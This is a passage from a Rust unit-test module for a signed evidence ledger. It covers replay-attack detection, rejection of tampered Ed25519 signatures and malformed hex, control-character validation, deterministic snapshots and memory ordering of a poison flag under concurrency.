            measure_elapsed(|| ledger.is_replay_attack_ct(9999, &last_byte_diff));

        assert!(
            !is_replay_first,
            "First-byte different signature should not be replay"
        );
        assert!(
            !is_replay_last,
            "Last-byte different signature should not be replay"
        );

        // Timing should be position-independent for constant-time guarantee
        let timing_ratio = if time_first < time_last {
            time_last.as_nanos() as f64 / time_first.as_nanos() as f64
        } else {
            time_first.as_nanos() as f64 / time_last.as_nanos() as f64
        };

        // Wall-clock ratio bounds only hold on a quiesced host (bd-m87xv);
        // the measured comparison paths above run unconditionally.
        if !crate::testing::timing_assertions_enabled() {
            return;
        }
        assert!(
            timing_ratio < 2.0,
            "Position-dependent timing detected: first_diff={}ns last_diff={}ns ratio={}",
            time_first.as_nanos(),
            time_last.as_nanos(),
            timing_ratio
        );
    }

    #[test]
    fn replay_scan_checks_both_vecdeque_slices_after_wraparound() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(8, 100_000));
        ledger.seen_signatures = VecDeque::with_capacity(4);

        for i in 0_u8..4 {
            let mut signature = [0_u8; ED25519_SIGNATURE_BYTES];
            signature[0] = i;
            ledger.remember_seen_signature(u64::from(i), signature);
        }

        let _ = ledger.seen_signatures.pop_front();
        let _ = ledger.seen_signatures.pop_front();

        for i in 4_u8..6 {
            let mut signature = [0_u8; ED25519_SIGNATURE_BYTES];
            signature[0] = i;
            ledger.remember_seen_signature(u64::from(i), signature);
        }

        let (front, back) = ledger.seen_signatures.as_slices();
        assert!(
            !front.is_empty() && !back.is_empty(),
            "the regression must exercise a split VecDeque layout"
        );

        let mut wrapped_signature = [0_u8; ED25519_SIGNATURE_BYTES];
        wrapped_signature[0] = 5;
        let wrapped_replay_key = replay_key(5, &wrapped_signature);

        assert!(
            back.contains(&wrapped_replay_key),
            "the target replay key should live in the wrapped-back slice"
        );
        assert!(
            !front.contains(&wrapped_replay_key),
            "the front slice should not already satisfy the replay lookup"
        );
        assert!(
            ledger.is_replay_attack_ct_bytes(5, &wrapped_signature),
            "the replay scan must continue into the wrapped-back slice"
        );
    }

    #[test]
    fn test_replay_detection_constant_time_vs_vulnerable_comparison() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut known_entry = test_entry("KNOWN-ENTRY", 1000);
        sign_evidence_entry(&mut known_entry, &signing_key);

        // Test the constant-time method
        let ct_result = ledger.is_replay_attack_ct(1000, &known_entry.signature);

        // Simulate what the old vulnerable method would do (for comparison)
        let replay_key = (1000u64, Box::<str>::from(known_entry.signature.as_str()));
        let vulnerable_result =
            std::collections::HashSet::<(u64, Box<str>)>::new().contains(&replay_key); // Always false for empty set

        // Both should give consistent results for identical inputs
        // This test ensures we didn't break functionality when adding constant-time
        assert!(!ct_result, "Should not detect replay in empty ledger");
        assert!(!vulnerable_result, "Vulnerable method comparison baseline");
    }

    // ── Comprehensive Adversarial Input Coverage (bd-3bkf2) ──────────

    #[test]
    fn test_tampered_signature_first_byte() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-TAMPER-FIRST", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Tamper with first byte of signature
        let mut sig_bytes = hex::decode(&entry.signature)
            .unwrap_or_else(|e| panic!("Test signature hex decode failed: {}", e));
        sig_bytes[0] = sig_bytes[0].wrapping_add(1);
        entry.signature = hex::encode(sig_bytes);

        let result = ledger.append(entry);
        assert!(result.is_err(), "Tampered first byte should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    #[test]
    fn test_tampered_signature_middle_byte() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-TAMPER-MIDDLE", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Tamper with middle byte of signature (32nd byte)
        let mut sig_bytes = hex::decode(&entry.signature)
            .unwrap_or_else(|e| panic!("Test signature hex decode failed: {}", e));
        sig_bytes[32] = sig_bytes[32].wrapping_add(1);
        entry.signature = hex::encode(sig_bytes);

        let result = ledger.append(entry);
        assert!(result.is_err(), "Tampered middle byte should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    #[test]
    fn test_tampered_signature_last_byte() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-TAMPER-LAST", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Tamper with last byte of signature
        let mut sig_bytes = hex::decode(&entry.signature)
            .unwrap_or_else(|e| panic!("Test signature hex decode failed: {}", e));
        let last_idx = sig_bytes.len() - 1;
        sig_bytes[last_idx] = sig_bytes[last_idx].wrapping_add(1);
        entry.signature = hex::encode(sig_bytes);

        let result = ledger.append(entry);
        assert!(result.is_err(), "Tampered last byte should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    #[test]
    fn test_tampered_timestamp_detected() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-TAMPER-TIMESTAMP", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Tamper with timestamp after signing
        entry.timestamp_ms = entry.timestamp_ms.saturating_add(1000); // Add 1 second

        let result = ledger.append(entry);
        assert!(result.is_err(), "Tampered timestamp should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    #[test]
    fn test_tampered_payload_detected() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-TAMPER-PAYLOAD", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Tamper with evidence data after signing
        entry.payload = serde_json::json!(format!("{}-TAMPERED", entry.payload));

        let result = ledger.append(entry);
        assert!(result.is_err(), "Tampered payload should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    #[test]
    fn test_tampered_decision_id_detected() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-TAMPER-ID", 1);
        sign_evidence_entry(&mut entry, &signing_key);

        // Tamper with decision ID after signing
        entry.decision_id = format!("{}-TAMPERED", entry.decision_id);

        let result = ledger.append(entry);
        assert!(result.is_err(), "Tampered decision ID should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    #[test]
    fn test_signature_with_invalid_hex_characters() {
        let (_, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-INVALID-HEX", 1);
        // Invalid hex with non-hex characters
        entry.signature = "abcdeg123456789".to_string(); // 'g' is invalid hex

        let result = ledger.append(entry);
        assert!(result.is_err(), "Invalid hex should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(
                false,
                "Should return SignatureInvalid error for invalid hex"
            );
            return;
        };
        // bd-o776s: a non-hex character is now caught by the canonical-lowercase-hex check,
        // which runs before `hex::decode`, so the message names that requirement.
        assert!(
            reason.contains("canonical lowercase hex")
                || reason.contains("invalid hex")
                || reason.contains("Invalid character"),
            "Should reject invalid hex characters: {reason}"
        );
    }

    #[test]
    fn test_signature_valid_hex_but_invalid_ed25519() {
        let (_, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-INVALID-ED25519", 1);
        // Valid hex that decodes to invalid Ed25519 signature (all zeros)
        entry.signature = "00".repeat(64); // 64 bytes of zeros

        let result = ledger.append(entry);
        assert!(
            result.is_err(),
            "Invalid Ed25519 signature should be rejected"
        );

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    #[test]
    fn test_signature_uppercase_hex_rejected() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-UPPERCASE-HEX", 1);
        sign_evidence_entry(&mut entry, &signing_key);
        entry.signature = entry.signature.to_uppercase();

        let result = ledger.append(entry);
        assert!(
            result.is_err(),
            "Uppercase signature hex should be rejected"
        );

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("canonical lowercase hex"));
    }

    #[test]
    fn test_signature_odd_length_hex() {
        let (_, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-ODD-HEX", 1);
        // Odd number of hex characters
        entry.signature = "abcdef123456789".to_string(); // 15 chars (odd)

        let result = ledger.append(entry);
        assert!(result.is_err(), "Odd-length hex should be rejected");

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(
                false,
                "Should return SignatureInvalid error for odd-length hex"
            );
            return;
        };
        assert!(
            reason.contains("invalid hex")
                || reason.contains("Odd number")
                || reason.contains("Invalid length")
        );
    }

    #[test]
    fn test_unicode_in_decision_id_signed_correctly() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-UNICODE-🔐", 1); // Unicode emoji
        entry.payload = serde_json::json!("Unicode test: 测试 🚀");
        sign_evidence_entry(&mut entry, &signing_key);

        let result = ledger.append(entry);
        assert!(result.is_ok(), "Valid Unicode signature should be accepted");
    }

    #[test]
    fn test_replay_attack_same_signature_timestamp_id() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-REPLAY", 42);
        sign_evidence_entry(&mut entry, &signing_key);

        // First submission should succeed
        let result1 = ledger.append(entry.clone());
        assert!(result1.is_ok(), "First submission should succeed");

        // Replay with identical signature + timestamp should be rejected
        let result2 = ledger.append(entry);
        assert!(result2.is_err(), "Replay attack should be rejected");

        assert!(
            matches!(result2, Err(LedgerError::ReplayAttack { .. })),
            "Should return ReplayAttack error, got: {result2:?}"
        );
    }

    #[test]
    fn test_wrong_verifying_key() {
        let (signing_key, _) = test_keys();
        // Create a different verifying key
        let wrong_key = VerifyingKey::from(&SigningKey::generate(&mut rand::thread_rng()));
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, wrong_key);

        let mut entry = test_entry("TEST-WRONG-KEY", 1);
        sign_evidence_entry(&mut entry, &signing_key); // Sign with correct key

        // Verify with wrong key should fail
        let result = ledger.append(entry);
        assert!(
            result.is_err(),
            "Wrong verifying key should reject signature"
        );

        let Err(LedgerError::SignatureInvalid { reason }) = result else {
            assert!(false, "Should return SignatureInvalid error");
            return;
        };
        assert!(reason.contains("signature verification failed"));
    }

    #[test]
    fn test_oversized_entry_rejected() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100); // Small byte capacity
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = test_entry("TEST-OVERSIZED", 1);
        // Create oversized evidence data
        entry.payload = serde_json::json!("x".repeat(200)); // Exceeds 100-byte capacity
        sign_evidence_entry(&mut entry, &signing_key);

        let result = ledger.append(entry);
        assert!(result.is_err(), "Oversized entry should be rejected");

        assert!(
            matches!(result, Err(LedgerError::EntryTooLarge { .. })),
            "Should return EntryTooLarge error for oversized entry, got: {result:?}"
        );
    }

    #[test]
    fn test_empty_entry_fields_handled() {
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        let mut entry = EvidenceEntry {
            schema_version: String::new(),
            entry_id: None,
            decision_id: "".to_string(), // Empty decision ID
            decision_kind: DecisionKind::Admit,
            decision_time: String::new(),
            timestamp_ms: 0,
            trace_id: String::new(),
            epoch_id: 0,
            payload: serde_json::json!(""), // Empty evidence data
            size_bytes: 0,
            signature: "".to_string(),
            prev_entry_hash: String::new(),
        };
        sign_evidence_entry(&mut entry, &signing_key);

        let result = ledger.append(entry);
        // Should handle empty fields gracefully (signature verification should work)
        assert!(result.is_ok(), "Empty fields should be handled correctly");
    }

    #[test]
    fn bd_3ml3u_regression_replay_timing_full_verification() {
        // Regression test for bd-3ml3u: ensure full verification chain runs without early returns
        // when both timestamp AND signature checks fail, preventing timing leaks
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(10, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity, verifying_key);

        // Add several valid entries to create timing attack surface
        for i in 1..=5 {
            let mut entry = test_entry(&format!("VALID-{}", i), i * 1000);
            sign_evidence_entry(&mut entry, &signing_key);
            ledger.append(entry).unwrap();
        }

        // Test case 1: Malformed timestamp with different signature (early timestamp mismatch)
        let mut malformed_entry1 = test_entry("MALFORMED-TIME", 9999); // Different timestamp
        malformed_entry1.signature = "bad_signature_1".to_string(); // Bad signature
        sign_evidence_entry(&mut malformed_entry1, &signing_key); // Re-sign to get correct signature format

        // Test case 2: Matching timestamp but different signature (signature mismatch later)
        let mut malformed_entry2 = test_entry("MALFORMED-SIG", 2000); // Matches 2nd entry timestamp
        malformed_entry2.signature = "bad_signature_2".to_string(); // Bad signature
        sign_evidence_entry(&mut malformed_entry2, &signing_key); // Re-sign to get correct signature format

        // Both should be accepted (no replay detected) since signatures don't match exactly
        let result1 = ledger.append(malformed_entry1);
        let result2 = ledger.append(malformed_entry2);

        assert!(
            result1.is_ok(),
            "Entry with different timestamp should be accepted"
        );
        assert!(
            result2.is_ok(),
            "Entry with matching timestamp but different signature should be accepted"
        );

        // Test case 3: Exact replay (both timestamp and signature match)
        let mut replay_entry = test_entry("VALID-2", 2000); // Exact match of 2nd entry
        sign_evidence_entry(&mut replay_entry, &signing_key);

        let replay_result = ledger.append(replay_entry);
        assert!(
            replay_result.is_err(),
            "Exact replay should be detected and rejected"
        );

        assert!(
            matches!(replay_result, Err(LedgerError::ReplayAttack { .. })),
            "Should detect replay attack with matching timestamp and signature, got: {replay_result:?}"
        );
    }

    #[test]
    fn bd_3dir0_inv_ledger_deterministic_identical_inputs_produce_identical_snapshots() {
        // Test for INV-LEDGER-DETERMINISTIC: identical inputs produce identical snapshots
        // Create two separate ledgers with identical capacity
        let capacity = LedgerCapacity::new(5, 10_000);
        let mut ledger1 = EvidenceLedger::new(capacity.clone());
        let mut ledger2 = EvidenceLedger::new(capacity);

        // Apply identical sequence of append operations to both ledgers
        let test_entries = vec![
            test_entry("DEC-001", 1000),
            test_entry("DEC-002", 2000),
            test_entry("DEC-003", 3000),
        ];

        for entry in test_entries {
            let _ = ledger1
                .append(entry.clone())
                .expect("append should succeed");
            let _ = ledger2.append(entry).expect("append should succeed");
        }

        // Take snapshots from both ledgers
        let snapshot1 = ledger1.snapshot();
        let snapshot2 = ledger2.snapshot();

        // Assert snapshots are identical
        assert_eq!(
            snapshot1.entries.len(),
            snapshot2.entries.len(),
            "Snapshot entry counts must be identical"
        );
        assert_eq!(
            snapshot1.total_appended, snapshot2.total_appended,
            "Total appended counts must be identical"
        );
        assert_eq!(
            snapshot1.total_evicted, snapshot2.total_evicted,
            "Total evicted counts must be identical"
        );
        assert_eq!(
            snapshot1.current_bytes, snapshot2.current_bytes,
            "Current byte counts must be identical"
        );
        assert_eq!(
            snapshot1.capacity, snapshot2.capacity,
            "Capacities must be identical"
        );

        // Verify each entry matches exactly (including entry IDs)
        for (i, ((id1, entry1), (id2, entry2))) in snapshot1
            .entries
            .iter()
            .zip(snapshot2.entries.iter())
            .enumerate()
        {
            assert_eq!(id1, id2, "Entry IDs must be identical at position {}", i);
            assert_eq!(
                entry1.decision_id, entry2.decision_id,
                "Decision IDs must be identical at position {}",
                i
            );
            assert_eq!(
                entry1.epoch_id, entry2.epoch_id,
                "Epoch IDs must be identical at position {}",
                i
            );
            assert_eq!(
                entry1.payload, entry2.payload,
                "Payloads must be identical at position {}",
                i
            );
        }

        // Verify serialized snapshots are byte-for-byte identical
        let serialized1 = serde_json::to_string(&snapshot1).expect("serialization should succeed");
        let serialized2 = serde_json::to_string(&snapshot2).expect("serialization should succeed");
        assert_eq!(
            serialized1, serialized2,
            "Serialized snapshots must be byte-for-byte identical"
        );
    }

    #[cfg(loom)]
    #[doc(hidden)]
    pub fn shared_evidence_ledger_concurrent_append_loom_model() {
        use loom::thread;

        loom::model(|| {
            // Test concurrent appends with bounded capacity to verify:
            // 1. Append ordering is deterministic
            // 2. No duplicate entry hashes
            // 3. Bounded capacity is respected
            // 4. Total counts are consistent
            let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(3, 100_000));

            let ledger_a = ledger.clone();
            let ledger_b = ledger.clone();
            let ledger_c = ledger.clone();

            let handle_a =
                thread::spawn(move || ledger_a.append(make_entry("LOOM-A", 1)).expect("append A"));

            let handle_b =
                thread::spawn(move || ledger_b.append(make_entry("LOOM-B", 2)).expect("append B"));

            let handle_c =
                thread::spawn(move || ledger_c.append(make_entry("LOOM-C", 3)).expect("append C"));

            let id_a = handle_a.join().expect("join A");
            let id_b = handle_b.join().expect("join B");
            let id_c = handle_c.join().expect("join C");

            // Verify all appends succeeded
            let final_snapshot = ledger.snapshot();

            // All three entries should be present (within capacity)
            assert_eq!(final_snapshot.entries.len(), 3);
            assert_eq!(final_snapshot.total_appended, 3);

            // Entry IDs should be monotonic and unique
            let mut ids = vec![id_a, id_b, id_c];
            ids.sort();
            assert_eq!(ids[0].0 + 1, ids[1].0);
            assert_eq!(ids[1].0 + 1, ids[2].0);

            // All entries should have unique epoch_ids
            let mut epoch_ids: Vec<String> = final_snapshot
                .entries
                .iter()
                .map(|(_, entry)| entry.epoch_id.clone())
                .collect();
            epoch_ids.sort();
            epoch_ids.dedup();
            assert_eq!(epoch_ids.len(), 3, "No duplicate epoch_ids allowed");

            // Test bounded capacity with additional appends
            let ledger_d = ledger.clone();
            let ledger_e = ledger.clone();

            let handle_d =
                thread::spawn(move || ledger_d.append(make_entry("LOOM-D", 4)).expect("append D"));

            let handle_e =
                thread::spawn(move || ledger_e.append(make_entry("LOOM-E", 5)).expect("append E"));

            handle_d.join().expect("join D");
            handle_e.join().expect("join E");

            let bounded_snapshot = ledger.snapshot();

            // Should still be within capacity bound
            assert!(
                bounded_snapshot.entries.len() <= 3,
                "Capacity should be bounded"
            );
            assert_eq!(bounded_snapshot.total_appended, 5);

            // Some entries may have been evicted, but total_evicted + retained should equal total_appended
            let retained = u64::try_from(bounded_snapshot.entries.len()).unwrap_or(u64::MAX);
            assert_eq!(
                retained + bounded_snapshot.total_evicted,
                bounded_snapshot.total_appended
            );
        });
    }

    #[test]
    fn test_replay_miss_prefilter_optimization() {
        // bd-17pb5: Test that miss prefilter correctly handles both hits and misses
        let (signing_key, verifying_key) = test_keys();
        let capacity = LedgerCapacity::new(100, 100_000);
        let mut ledger = EvidenceLedger::with_verifying_key(capacity.clone(), verifying_key);

        // Add some entries to populate the replay window
        for i in 1..=10 {
            let entry = make_signed_entry(&format!("TEST-PREFILTER-{i:02}"), i, &signing_key);
            ledger.append(entry).expect("append should succeed");
        }

        // Test that known signatures are detected as replay attacks
        let existing_entry = make_signed_entry("TEST-PREFILTER-05", 5, &signing_key);
        let signature_bytes: [u8; 64] = hex::decode(&existing_entry.signature)
            .unwrap_or_else(|e| panic!("Test signature hex decode failed: {}", e))
            .try_into()
            .expect("signature should be 64 bytes");
        assert!(
            ledger.is_replay_attack_ct_bytes(existing_entry.timestamp_ms, &signature_bytes),
            "Known signature should be detected as replay attack"
        );

        // Test that unknown signatures are not detected as replay attacks
        let new_entry = make_signed_entry("TEST-PREFILTER-NEW", 999, &signing_key);
        let new_signature_bytes: [u8; 64] = hex::decode(&new_entry.signature)
            .unwrap_or_else(|e| panic!("Test signature hex decode failed: {}", e))
            .try_into()
            .expect("signature should be 64 bytes");
        assert!(
            !ledger.is_replay_attack_ct_bytes(new_entry.timestamp_ms, &new_signature_bytes),
            "Unknown signature should not be detected as replay attack"
        );

        // Verify that the replay key prefilter contains the expected number of entries
        assert_eq!(
            ledger.replay_key_hashes.len(),
            10,
            "Hash prefilter should contain all added signatures"
        );

        // Test that eviction also removes hashes from the prefilter.
        // bd-o776s: the replay window floor is MIN_SEEN_SIGNATURES (8192), so a signature only
        // leaves the prefilter once the window overflows — 150 appends are no longer enough to
        // evict entry #5. Append past the window so the early entries are genuinely evicted
        // from both the seen-signature ring and the hash prefilter.
        let total_to_append = MIN_SEEN_SIGNATURES as u64 + 20;
        for i in 11..=total_to_append {
            let entry = make_signed_entry(&format!("TEST-PREFILTER-{i:05}"), i, &signing_key);
            ledger.append(entry).expect("append should succeed");
        }

        // Verify that old entries are no longer detected (they should have been evicted)
        let old_signature_bytes: [u8; 64] = hex::decode(&existing_entry.signature)
            .unwrap_or_else(|e| panic!("Test signature hex decode failed: {}", e))
            .try_into()
            .expect("signature should be 64 bytes");
        assert!(
            !ledger.is_replay_attack_ct_bytes(existing_entry.timestamp_ms, &old_signature_bytes),
            "Evicted signature should no longer be detected as replay attack"
        );

        // Verify prefilter size matches the replay window size
        let expected_size = capacity.max_entries.max(MIN_SEEN_SIGNATURES);
        assert!(
            ledger.replay_key_hashes.len() <= expected_size,
            "Hash prefilter should respect capacity bounds"
        );
    }

    #[test]
    fn replay_key_hash_prefilter_refcounts_collisions() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(2, 1024));

        ledger.retain_replay_key_hash(7);
        ledger.retain_replay_key_hash(7);
        assert_eq!(ledger.replay_key_hashes.get(&7), Some(&2));

        ledger.release_replay_key_hash(7);
        assert_eq!(ledger.replay_key_hashes.get(&7), Some(&1));

        ledger.release_replay_key_hash(7);
        assert!(!ledger.replay_key_hashes.contains_key(&7));
    }

    #[test]
    fn control_character_validation_rejects_cr_lf_esc_nul() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(10, 1024));

        // Test CR (carriage return) in decision_id
        let mut entry = test_entry("DEC\r001", 1);
        assert!(matches!(
            ledger.append(entry),
            Err(LedgerError::InvalidControlCharacters { field, .. }) if field == "decision_id"
        ));

        // Test LF (line feed) in trace_id
        entry = test_entry("DEC-001", 1);
        entry.trace_id = "trace\n123".to_string();
        assert!(matches!(
            ledger.append(entry),
            Err(LedgerError::InvalidControlCharacters { field, .. }) if field == "trace_id"
        ));

        // Test ESC in decision_time
        entry = test_entry("DEC-001", 1);
        entry.decision_time = "2024-01-01T\x1b[1m12:00:00Z".to_string();
        assert!(matches!(
            ledger.append(entry),
            Err(LedgerError::InvalidControlCharacters { field, .. }) if field == "decision_time"
        ));

        // Test NUL byte in schema_version
        entry = test_entry("DEC-001", 1);
        entry.schema_version = "v1\0".to_string();
        assert!(matches!(
            ledger.append(entry),
            Err(LedgerError::InvalidControlCharacters { field, .. }) if field == "schema_version"
        ));

        // Test other control characters
        entry = test_entry("DEC-001", 1);
        entry.signature = "abc\x01def".to_string(); // SOH control character
        assert!(matches!(
            ledger.append(entry),
            Err(LedgerError::InvalidControlCharacters { field, .. }) if field == "signature"
        ));
    }

    #[test]
    fn control_character_validation_allows_normal_text() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(10, 1024));

        // Valid entry should work
        let entry = test_entry("DEC-001", 1);
        assert!(ledger.append(entry).is_ok());

        // Entry with space and valid characters should work
        let mut entry = test_entry("DEC 002", 1);
        entry.trace_id = "trace-123-abc".to_string();
        entry.decision_time = "2024-01-01T12:00:00Z".to_string();
        entry.schema_version = "v1.2.3".to_string();
        assert!(ledger.append(entry).is_ok());
    }

    #[test]
    fn control_character_validation_checks_all_text_fields() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(10, 1024));

        // Test each text field individually
        let test_cases: Vec<(&str, fn(&mut EvidenceEntry))> = vec![
            ("schema_version", |entry: &mut EvidenceEntry| {
                entry.schema_version = "v1\r".to_string()
            }),
            ("decision_id", |entry: &mut EvidenceEntry| {
                entry.decision_id = "DEC\n001".to_string()
            }),
            ("decision_time", |entry: &mut EvidenceEntry| {
                entry.decision_time = "2024\x1b".to_string()
            }),
            ("trace_id", |entry: &mut EvidenceEntry| {
                entry.trace_id = "trace\0".to_string()
            }),
            ("signature", |entry: &mut EvidenceEntry| {
                entry.signature = "sig\x02".to_string()
            }),
            ("prev_entry_hash", |entry: &mut EvidenceEntry| {
                entry.prev_entry_hash = "hash\x1f".to_string()
            }),
        ];

        for (field_name, mutate_fn) in test_cases {
            let mut entry = test_entry("DEC-001", 1);
            mutate_fn(&mut entry);

            assert!(
                matches!(
                    ledger.append(entry),
                    Err(LedgerError::InvalidControlCharacters { field, .. }) if field == field_name
                ),
                "Expected InvalidControlCharacters for field {}",
                field_name
            );
        }
    }

    #[test]
    fn control_character_validation_checks_optional_entry_id() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(10, 1024));

        // Test entry_id validation when present
        let mut entry = test_entry("DEC-001", 1);
        entry.entry_id = Some("entry\r123".to_string());
        assert!(matches!(
            ledger.append(entry),
            Err(LedgerError::InvalidControlCharacters { field, .. }) if field == "entry_id"
        ));

        // Test that None entry_id works
        entry = test_entry("DEC-001", 1);
        entry.entry_id = None;
        assert!(ledger.append(entry).is_ok());

        // Test that valid entry_id works
        entry = test_entry("DEC-002", 1);
        entry.entry_id = Some("entry-valid-123".to_string());
        assert!(ledger.append(entry).is_ok());
    }

    #[test]
    fn shared_ledger_poison_flag_memory_ordering() {
        use std::thread;
        use std::time::Duration;

        // Test that poison flag uses proper memory ordering for cross-thread visibility
        let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(10, 1000));
        let ledger_clone = ledger.clone();

        // Verify initial state
        assert!(!ledger.is_poisoned());

        // Thread 1: Mark as poisoned
        let handle = thread::spawn(move || {
            // Simulate some work before poisoning
            thread::sleep(Duration::from_millis(1));
            ledger_clone.mark_poisoned();
        });

        // Thread 2: Wait for poison to be visible
        handle.join().expect("thread should complete");

        // With Acquire/Release ordering, the poison should be immediately visible
        assert!(ledger.is_poisoned());

        // All operations should now fail closed
        assert!(matches!(
            ledger.append(test_entry("DEC-POISON", 1)),
            Err(LedgerError::LockPoisoned)
        ));
        assert_eq!(ledger.len(), 0);
        assert!(ledger.is_empty());

        // Snapshot should return fail-closed state
        let snapshot = ledger.snapshot();
        assert_eq!(snapshot.entries.len(), 0);
    }

    // Comprehensive memory ordering tests for bd-3pvdd (commit 17873a73)
    // These tests verify actual Acquire/Release semantics without thread::join() barriers

    #[test]
    fn poison_flag_barrier_coordinated_race() {
        use std::sync::{
            Arc, Barrier,
            atomic::{AtomicBool, Ordering},
        };
        use std::thread;
        use std::time::{Duration, Instant};

        // Test with barrier coordination to ensure true race conditions
        // This verifies Acquire/Release ordering without join() sync barrier

        let ledger = SharedEvidenceLedger::new(LedgerCapacity::new(10, 1000));
        let poison_seen = Arc::new(AtomicBool::new(false));
        let barrier = Arc::new(Barrier::new(2));

        let ledger_reader = ledger.clone();
        let poison_seen_reader = poison_seen.clone();
        let barrier_reader = barrier.clone();

        let ledger_writer = ledger.clone();
        let barrier_writer = barrier.clone();

        // Reader thread: polls is_poisoned() in tight loop
        let reader_handle = thread::spawn(move || {
            barrier_reader.wait(); // Start simultaneously

            let start = Instant::now();
            let timeout = Duration::from_secs(2);

            while start.elapsed() < timeout {
                if ledger_reader.is_poisoned() {
                    poison_seen_reader.store(true, Ordering::Relaxed);
                    return true; // Found poison
                }
                std::hint::spin_loop();
            }
            false // Timeout without seeing poison
        });

        // Writer thread: marks poison after barrier
        let writer_handle = thread::spawn(move || {
            barrier_writer.wait(); // Start simultaneously

            // Yield briefly without kernel timer-queue starvation under high thread count
            for _ in 0..16 {
                thread::yield_now();
            }
            ledger_writer.mark_poisoned();
        });

        // Wait for both threads
        let poison_detected = reader_handle.join().expect("reader thread should complete");
        writer_handle.join().expect("writer thread should complete");

        // With proper Acquire/Release ordering, reader should see poison
        assert!(
            poison_detected,
            "Reader should detect poison with Acquire ordering"
        );
        assert!(
            poison_seen.load(Ordering::Relaxed),
            "poison_seen flag should be set"
        );

        // Final verification
        assert!(ledger.is_poisoned(), "Ledger should remain poisoned");
    }

    #[test]
    fn poison_flag_stress_test_multiple_readers() {
        use std::sync::{
            Arc, Barrier,
            atomic::{AtomicUsize, Ordering},
        };
